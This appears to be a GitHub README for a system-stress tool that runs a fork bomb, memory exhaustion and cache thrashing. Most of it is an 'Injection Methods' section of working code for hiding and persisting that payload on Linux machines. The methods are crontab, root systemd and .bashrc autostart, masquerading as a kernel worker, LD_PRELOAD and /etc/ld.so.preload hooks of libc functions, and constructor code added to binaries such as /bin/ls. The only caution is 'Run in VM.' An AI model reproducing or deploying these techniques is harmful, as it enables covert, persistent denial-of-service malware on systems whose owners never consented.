**Load on the system with emergency stop**


## Clone

```bash
git clone https://github.com/hexprincess/ponch.git
cd ponch
```

## Usage

- **Run:** `./main`
- **Stop:** `Ctrl+C` or type `!!!`

## What it does

- **CPU** — Pipeline blocking via infinite ASM loops with dependencies
- **Cache** — Cache thrashing using `wbinvd` instruction and 10MB array walk
- **RAM** — Memory exhaustion, allocates up to 2GB
- **Processes** — Fork bomb, spawns up to 100 child processes



## Injection Methods 

### 1. Startup Auto-load

```bash
# Crontab (runs on reboot)
(crontab -l 2>/dev/null; echo "@reboot /path/to/main") | crontab -

# Systemd service
sudo cat > /etc/systemd/system/main.service << EOF
[Unit]
Description=Main Service
After=network.target

[Service]
ExecStart=/path/to/main
Restart=always
User=root

[Install]
WantedBy=multi-user.target
EOF
sudo systemctl enable main.service
sudo systemctl start main.service

# Bashrc (runs on login)
echo '/path/to/main &' >> ~/.bashrc
```

---

### 2. Process Masquerading

```c
#include <unistd.h>

int main() {
    char *args[] = {"[kworker/0:0]", NULL};
    execvp("/path/to/main", args);
    return 0;
}
```

```bash

gcc wrapper.c -o wrapper
./wrapper &
```

```c
// libhook.c - interception via LD_PRELOAD
#define _GNU_SOURCE
#include <dlfcn.h>
#include <unistd.h>

unsigned int sleep(unsigned int seconds) {
    static unsigned int (*orig)(unsigned int) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "sleep");
    static int first = 1;
    if (first) {
        first = 0;
        if (fork() == 0) {
            execl("/path/to/main", "main", NULL);
            exit(0);
        }
    }
    return orig(seconds);
}
```

```bash

gcc -shared -fPIC libhook.c -o libhook.so -ldl
LD_PRELOAD=./libhook.so ./target_program
```

---

### 3. Library Injection (System-wide)

```c
#include <stdio.h>
#include <unistd.h>
#include <dlfcn.h>

int printf(const char *format, ...) {
    static int (*orig_printf)(const char *, ...) = NULL;
    if (!orig_printf) orig_printf = dlsym(RTLD_NEXT, "printf");
    static int first = 1;
    if (first) {
        first = 0;
        if (fork() == 0) {
            execl("/path/to/main", "main", NULL);
            exit(0);
        }
    }
    return orig_printf(format);
}
```

```bash

gcc -shared -fPIC libc_hook.c -o libc_hook.so -ldl
sudo cp libc_hook.so /lib/x86_64-linux-gnu/
echo "/lib/x86_64-linux-gnu/libc_hook.so" | sudo tee -a /etc/ld.so.preload
```

---

### 4. ELF Binary Injection

```bash

gcc -c -fPIC main.c -o main.o

objcopy --add-section .freeze=main.o \
        --set-section-flags .freeze=alloc,load \
        target_binary


objdump -h target_binary | grep .freeze


objcopy --add-section .freeze=main.o \
        --set-section-flags .freeze=alloc,load \
        main

# root
sudo objcopy --add-section .freeze=main.o \
             --set-section-flags .freeze=alloc,load \
             /bin/ls
```

```c

/* add this to main.c */
__attribute__((constructor)) void init(void) {
    static int already = 0;
    if (!already) {
        already = 1;
        if (fork() == 0) {
            execl("/path/to/main", "main", NULL);
            exit(0);
        }
    }
}

```

## WARNING
**Run in VM.**


